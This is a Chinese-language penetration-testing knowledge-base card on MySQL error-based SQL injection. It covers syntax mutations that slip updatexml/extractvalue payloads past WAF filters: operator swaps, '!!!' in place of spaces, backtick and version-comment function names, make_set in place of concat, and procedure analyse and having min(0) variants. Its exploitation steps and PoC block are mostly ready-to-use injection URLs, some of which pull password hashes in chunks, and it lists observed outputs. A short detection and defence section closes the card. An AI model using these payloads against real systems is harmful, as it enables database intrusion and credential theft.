---
id: web-generic-sqli-mysql-error-payload-syntax-mutation
title: MySQL 报错注入被过滤时的语法级变形：and→or/xor/&&/||/%7c、!!! 代空格、-`函数名`、make_set/export_set 代 concat、procedure analyse 与 having min(0) 变体
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-error-payload-syntax-mutation
tags:
- sqli
- mysql
- error-based
- waf-bypass
- updatexml
- extractvalue
- keyword-mutation
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V935
  verified_at: '2026-11-17T23:53:30+08:00'
  notes: 已对照原文与截图（18-23、26-27等）核对：xor!!!、/*!50000%7c*/、-`updatexMl`、/*!14400-`updatexMl`*/、make_set(3,0x7e,...)回显~,security、substr(md5,1,16/17,32)分片、LIMIT 1,1 procedure analyse(extractvalue...)、floor/having min(0) 变体均与原文一致。与 error-based-extraction（通用原理）、alternative-error-functions（函数族矩阵）为 related 非同链；补加与 mysql-limit-procedure-analyse（LIMIT 位置通道）的关联（原 dedup_review 未列该候选，经比对场景不同）。测试环境版本 MySQL 5.5.29 非受影响区间，affected_versions 已清空。未实测复现。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-error-payload-syntax-mutation/
draft: false
kb_aliases:
- updatexml 变形
- 报错注入绕过 WAF
- make_set 替代 concat
- export_set 报错
- procedure analyse 报错
- double query having min
- '!!! 代替空格'
- 报错注入分片读取
---

## 一句话结论

`updatexml`/`extractvalue` 报错注入被 WAF 拦时，不必立刻换函数家族，可以只改语法：布尔连接 `and` 换成 `or`/`xor`/`&&`/`||`/`|`（编码 `%7c`、`%26` 或写进 `/*!50000%7c*/`），空格用 `!!!` 代替，函数名写成 `-`updatexMl`` 并裹进版本注释，`concat(0x7e,(...),0x7e)` 换成 `make_set(3,0x7e,(...))` 或 `export_set`，子查询里的 `select` 可省略；extractvalue 还能套进 `LIMIT 1,1 procedure analyse(...)`；`floor(rand(0)*2)` 的重复键报错另有 `group by concat_ws(...) having min(0)` 变体。长数据（如 md5）用 `substr` 分段读取。

## 原理

- **布尔连接符等价**：`and` 被过滤时 `or`/`xor` 同义可用；MySQL 中 `&&`=`and`、`||`=`or`、`|` 按位或；`&` 的 URL 编码 `%26`、`|` 的 `%7c` 可躲过字符黑名单，也可把 `%7c` 放进版本注释 `/*!50000%7c*/` 让服务端展开。
- **`!!!` 充当分隔**：`xor!!!updatexml(...)` 中 `!` 是逻辑非，MySQL 将其解析为多重取非后仍对 `updatexml` 求值，而 WAF 看到的不是"关键字+空格"。
- **函数名变形**：`-`updatexMl``（前置负号 + 反引号包裹）+ 大小写混合（`updatexMl`）与版本注释 `/*!14400-`updatexMl`*/` 组合，既保持函数语义又避开按名称精确匹配。
- **`concat` 的替代**：`make_set(n,str1,str2,...)` 依据位掩码选择参数并以逗号连接返回；`make_set(3,0x7e,(select database()))` 返回 `~,security`，作为非法 XPath 触发 `updatexml` 错误时同样把数据带进错误信息（逗号分隔）。`export_set` 是同类替代。
- **省略 `select`**：`(database())` 直接调用函数作为表达式即可，`select` 被过滤时可去掉。
- **`procedure analyse` 通道**：`SELECT ... LIMIT 1,1 PROCEDURE ANALYSE(extractvalue(rand(),concat(0x3a,version())),1)` 让 MySQL 对结果列做统计分析，`extractvalue` 的非法 XPath 报错照常回显；这属于"结果集处理阶段"的报错触发。
- **重复键两式**：`floor(rand(0)*2)` 使 `GROUP BY` 生成的临时表主键重复（`Duplicate entry`）；`or 1 group by concat_ws(0x7e,database(),floor(rand(0)*2)) having min(0) or 1` 是 `having` 版本，两者都把拼接数据带进重复键错误。
- **分片原因**：`updatexml`/`extractvalue` 的错误信息约 32 字节上限，`substr(md5(password),1,16)`/`substr(...,17,32)` 分段读取即可拼出完整哈希。

## 触发条件

- MySQL 5.x（原文实测 MySQL 5.5.29、PHP 5.6.9），页面回显数据库错误。
- WAF 拦截 `and`/`updatexml`/`extractvalue`/`concat` 等关键字或空格，但未做 SQL 语义解析，未禁版本注释。
- 注入点可拼接布尔表达式（数字型或有引号闭合）。

## 利用步骤

1. 先确认报错回显与基本函数可用：`?id=1 and updatexml(1,concat(0x7e,(select database()),0x7e),1)`。
2. `and` 被拦时替换：`?id=1 xor!!!updatexml(1,concat(0x7e,(select database()),0x7e),1)--+` 或 `?id=1 /*!50000%7c*/ updatexml(...) --+`。
3. 函数名/括号被拦：`?id=1 /*!50000%7c*/ -`updatexMl`(1,concat(0x7e,(select database()),0x7e),1)--+`，再叠 `!!!` 与版本注释 `/*!14400-`updatexMl`*/`。
4. `concat` 被拦：换 `make_set(3,0x7e,(select database()))` 或 `export_set`；`select` 被拦则去掉，写 `(database())`。
5. 长度截断：用 `substr` 分段，如 `substr((select md5(password) from users limit 0,1),1,16)` 与 `substr(...,17,32)`。
6. 需要换通道：`extractvalue` + `procedure analyse`，或 `floor(rand(0)*2)`/`having min(0)` 重复键版本。

## PoC

原文在 sqli-labs Less-2 实测：

```text
?id=1 xor!!!updatexml(1,concat(0x7e,(select database()),0x7e),1)--+
?id=1 /*!50000%7c*/ updatexml(1,concat(0x7e,(select database()),0x7e),1)--+
?id=1 /*!50000%7c*/ -`updatexMl`(1,concat(0x7e,(select database()),0x7e),1)--+
?id=1 /*!50000%7c*/!!!/*!14400-`updatexMl`*/(1,concat(0x7e,(select database()),0x7e),1)--+
?id=1 /*!50000%7c*/!!!/*!14400-`updatexMl`*/(1,/*!12345`maKe_set`*/(3,0x7e,(select database())),1)--+
?id=1 and updatexml(1,concat(0x7e, substr((select md5(password) from users limit 0,1),1,16),0x7e),1)--+
?id=1 and updatexml(1,concat(0x7e, substr((select md5(password) from users limit 0,1),17,32),0x7e),1)--+
?id=1 LIMIT 1,1 procedure analyse(extractvalue(rand(),concat(0x3a,version())),1)--+
?id=1 and (select 1 from(select count(*),concat(database(),floor(rand(0)*2))x from information_schema.tables group by x)a)--+
?id=1 and (select 1 from(select count(*),concat((select (select (SELECT distinct concat(0x7e,table_name,0x7e) FROM information_schema.tables where table_schema=database() LIMIT 1,1)) from information_schema.tables limit 0,1),floor(rand(0)*2))x from information_schema.tables group by x)a)--+
? id=1 or 1 group by concat_ws(0x7e,database(),floor(rand(0)*2)) having min(0) or 1--+
```

实测回显：`XPATH syntax error: '~security~'`、`~,security`、`Duplicate entry '~emails~1' for key 'group_key'`、`Duplicate entry '~admin:admin#1' for key 'group_key'`、`XPATH syntax error: '5.5.29-log'`（procedure analyse 变体）等。

## 变体与关联

- **函数家族替换**：本卡讲的是同一 `updatexml`/`extractvalue` 的语法变形；若函数本身被彻底禁用，改用几何函数/GTID/JSON/exp/bigint 等（见 `web-generic-sqli-mysql-alternative-error-functions-version-matrix`）。
- **基础原理**：`web-generic-sqli-error-based-extraction`；MySQL 8 关键词报错见 `web-generic-sqli-mysql8-table-keyword-exp-error-bypass`。
- **变体**：`export_set()`、`name_const` 重复列名、`updatexml` 第一参数为 0/1 均可；`procedure analyse` 还可套 `extractvalue`/`updatexml` 的不同子查询。
- **关联**：`web-generic-sqli-mysql-limit-procedure-analyse`（注入点位于 LIMIT 子句时的同类通道；本卡则把 `LIMIT 1,1 procedure analyse(...)` 作为 WAF 过滤下的语法变形之一，场景不同）。

## 检测与防御

- **检测**：请求中出现 `updatexml`/`extractvalue`/`make_set`/`export_set`/`procedure analyse`/`floor(rand`、`!!!`、`%7c`、`%26`、`/*!`、`-`` 反引号函数名等特征；错误日志中 `XPATH syntax error`、`Duplicate entry`、`DOUBLE value is out of range` 同时出现于业务查询。
- **防御**：参数化查询；关闭生产 `display_errors`；WAF 做 SQL 语义/词法分析并规范化注释与编码；数据库账号降权（禁用 FILE 等），限制可访问 information_schema 的范围。
